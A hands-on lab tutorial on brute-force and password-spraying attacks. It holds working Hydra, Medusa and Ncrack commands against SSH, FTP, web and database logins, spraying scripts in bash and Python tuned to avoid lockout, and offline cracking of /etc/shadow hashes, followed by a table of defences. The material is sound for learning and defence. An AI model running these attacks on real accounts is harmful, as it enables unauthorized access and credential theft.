# Password Spraying & Brute Force — Lab

## Overview

Two approaches to credential attacks:

- **Brute force**: Many passwords against one user. Loud, fast, easy to detect.
- **Password spraying**: Few passwords against many users. Quiet, slow, harder to detect.

**WARNING: Test only against your own services. Unauthorized access attempts are illegal.**

---

## 1. Install Tools

```bash
sudo apt install -y hydra medusa ncrack hashcat john
```

Verify installation:

```bash
hydra -h 2>&1 | head -3
medusa --version
ncrack --version
```

---

## 2. Set Up a Target for Testing

### On your test VM — install and configure services

```bash
sudo apt install -y openssh-server vsftpd apache2
sudo systemctl enable --now ssh vsftpd apache2
```

### Create test users

```bash
sudo useradd -m testuser1
sudo useradd -m testuser2
sudo useradd -m admin
echo "testuser1:password123" | sudo chpasswd
echo "testuser2:qwerty123" | sudo chpasswd
echo "admin:admin123" | sudo chpasswd
```

### Verify SSH is accessible

```bash
ssh testuser1@localhost echo "SSH works"
# Enter password123 — should print "SSH works"
```

### Create wordlists

```bash
# User list
cat > users.txt <<EOF
root
admin
testuser1
testuser2
user
backup
EOF

# Password list
cat > passwords.txt <<EOF
password123
admin123
qwerty123
Winter2024!
Spring2024!
Password1
Welcome1
letmein
123456789
EOF
```

---

## 3. Hydra — Primary Brute Force Tool

### SSH

```bash
# Single user, password list
hydra -l testuser1 -P passwords.txt ssh://192.168.1.10

# User list, single password (spraying)
hydra -L users.txt -p "Winter2024!" ssh://192.168.1.10

# User list, password list
hydra -L users.txt -P passwords.txt ssh://192.168.1.10

# Custom port, tune threads
hydra -l admin -P passwords.txt -s 2222 -t 4 ssh://192.168.1.10

# Verbose, save results
hydra -l admin -P passwords.txt -o found-creds.txt -V ssh://192.168.1.10
```

### FTP

```bash
hydra -L users.txt -P passwords.txt ftp://192.168.1.10

# With specific port
hydra -l admin -P passwords.txt -s 2121 ftp://192.168.1.10
```

### HTTP POST form

```bash
# The syntax is: <url>:<form-body>:<failure-string>
# Identify the failure string by intentionally submitting wrong creds and
# checking the response page for text like "Invalid" or "incorrect"

hydra -l admin -P passwords.txt 192.168.1.10 http-post-form \
  "/login.php:user=^USER^&pass=^PASS^:Invalid"
```

### HTTP basic auth

```bash
hydra -l admin -P passwords.txt http-get://192.168.1.10/protected
```

### MySQL

```bash
hydra -l root -P passwords.txt mysql://192.168.1.10
```

### PostgreSQL

```bash
hydra -l postgres -P passwords.txt postgres://192.168.1.10
```

### SMB

```bash
hydra -l administrator -P passwords.txt smb://192.168.1.10
```

### Verify: test hydra against your SSH

```bash
hydra -l testuser1 -p "password123" ssh://192.168.1.10
# Should show: [22][ssh] host: 192.168.1.10  login: testuser1  password: password123
```

---

## 4. Medusa — Parallel Brute Force

### SSH

```bash
medusa -h 192.168.1.10 -U users.txt -P passwords.txt -M ssh

# With specific port and threads
medusa -h 192.168.1.10 -U users.txt -P passwords.txt -M ssh -n 2222 -t 4
```

### FTP

```bash
medusa -h 192.168.1.10 -U users.txt -P passwords.txt -M ftp
```

### HTTP

```bash
medusa -h 192.168.1.10 -U users.txt -P passwords.txt -M http \
  -m DIR:/login -m FORM:user=^USER^&pass=^PASS^ -m DENY-SIGNAL:"Invalid"
```

### Verify

```bash
medusa -h 192.168.1.10 -u testuser1 -p password123 -M ssh
# Success message confirms medusa works
```

---

## 5. Ncrack — High-Performance (from nmap project)

```bash
# SSH brute force
ncrack -p ssh --user root -P passwords.txt 192.168.1.10

# Multiple services
ncrack -p ssh,ftp --user admin -P passwords.txt 192.168.1.10

# User list, increase rate
ncrack -p ssh -U users.txt -P passwords.txt --rate 5 192.168.1.10

# Verbose output
ncrack -v -p ssh -U users.txt -P passwords.txt 192.168.1.10
```

---

## 6. Password Spraying — The Quiet Approach

### Strategy: One password → all users → wait → next password

### Spray with Hydra in a loop

```bash
#!/bin/bash
# Password spraying — one password across all users, with delays
TARGET="192.168.1.10"
USERS="users.txt"
PASSWORDS=("Winter2024!" "Spring2024!" "Summer2024!" "Password1" "Welcome1" "Qwerty123" "letmein" "admin123")

for pass in "${PASSWORDS[@]}"; do
    echo "[*] Trying password: $pass"
    hydra -L "$USERS" -p "$pass" ssh://$TARGET -t 1 -w 2 -o spray-results.txt
    sleep 45  # Wait between passwords to avoid lockout
done

echo "[+] Done. Found creds:"
grep "login:" spray-results.txt
```

### Spray with Python (paramiko)

```python
#!/usr/bin/env python3
import paramiko
import time
import sys

target = sys.argv[1] if len(sys.argv) > 1 else "192.168.1.10"
users = ["admin", "root", "testuser1", "testuser2", "jane", "john"]
passwords = ["Winter2024!", "Spring2024!", "Password1", "Welcome1", "Qwerty123"]

for pwd in passwords:
    print(f"[*] Trying password: {pwd}")
    for user in users:
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(target, username=user, password=pwd, timeout=5, banner_timeout=5)
            print(f"    [+] FOUND: {user}:{pwd}")
            client.close()
        except paramiko.AuthenticationException:
            pass  # Wrong password — expected
        except Exception as e:
            print(f"    [-] Error: {e}")
    time.sleep(60)
```

Save as `spray.py`, install dependency: `pip install paramiko`, run: `python3 spray.py 192.168.1.10`

---

## 7. Wordlist Generation

### CUPP (Common User Passwords Profiler)

```bash
git clone https://github.com/Mebus/cupp.git
cd cupp
python3 cupp.py -i
# Answer questions about the target (name, birthdate, pet, partner, etc.)
# Outputs a personalized wordlist tailored to the target
```

### Hashcat rule-based mutations

```bash
# Apply mutation rules to a base wordlist
hashcat --stdout base-words.txt -r /usr/share/hashcat/rules/best64.rule > mutated.txt

# Generate seasonal password patterns
for year in 2020 2021 2022 2023 2024 2025 2026; do
    echo "Spring${year}!"
    echo "Summer${year}!"
    echo "Fall${year}!"
    echo "Winter${year}!"
    echo "${year}${year}"
done > seasonal.txt

# Keyboard walks
echo "qwerty123" > keyboard.txt
echo "qwerty" >> keyboard.txt
echo "asdfgh123" >> keyboard.txt
echo "zxcvbn123" >> keyboard.txt
echo "1q2w3e4r" >> keyboard.txt
```

---

## 8. Detect Account Lockout

```bash
# Test lockout threshold on SSH
for i in $(seq 1 10); do
    hydra -l testuser1 -p "wrongpassword$i" ssh://192.168.1.10 -t 1 -w 2 2>/dev/null
    sleep 1
done

# Now try the real password — if it fails, lockout is active
hydra -l testuser1 -p "password123" ssh://192.168.1.10 -t 1 2>/dev/null
# If failed: lockout exists → slow your spray down
# If success: no lockout → brute force speed is limited only by rate
```

### Check login failures on the target

```bash
# See failed SSH attempts
sudo journalctl -u ssh --since "10 minutes ago" | grep "Failed password"

# Or check auth log
sudo tail -50 /var/log/auth.log | grep "Failed password"
```

---

## 9. Offline Cracking (Hashcat + John)

When you have password hashes (e.g., /etc/shadow), crack offline:

### John the Ripper

```bash
# Unshadow and crack
unshadow /etc/passwd /etc/shadow > hashes.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

### Hashcat

```bash
# Crack MD5 (mode 0)
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt

# Brute force with mask attack (8-char lowercase+digits)
hashcat -m 0 -a 3 hashes.txt ?l?l?l?l?l?l?d?d

# General shadow cracking (Linux SHA-512 crypt = mode 1800)
hashcat -m 1800 -a 0 shadow_hash.txt /usr/share/wordlists/rockyou.txt
```

---

## Defense / Comparison

| Defense | Brute force | Spraying | Notes |
|---|---|---|---|
| Account lockout (3-5 failures) | Stops | Partial | Spraying bypases if slow enough (1 attempt/user/cycle) |
| Rate limiting (per source IP) | Stops | Stops | Best if per-credential, not just per-connection |
| Fail2ban | Stops | Partial | Bans after N failures from same IP |
| CAPTCHA on login form | Stops | Stops | Inconvenient but effective |
| MFA / 2FA | Stops both | Stops both | Password alone is useless |
| SSH key-only auth | Stops both | Stops both | Eliminates password attack surface |
| Strong password policy | Slows | Slows | Only makes cracking take longer |

---

## Security Notes

- Password spraying is how real breaches happen — quiet, patient, distributed
- Fail2ban bans IPs, not attacks — attackers rotate IPs via proxies/botnets
- **2FA/MFA makes password attacks worthless** — deploy it everywhere
- Disable password auth on SSH: `PasswordAuthentication no` in `/etc/ssh/sshd_config`
- After the lab: run `journalctl -u ssh --since "1 hour ago" | grep "Failed" | wc -l` to see how noisy a real attack is
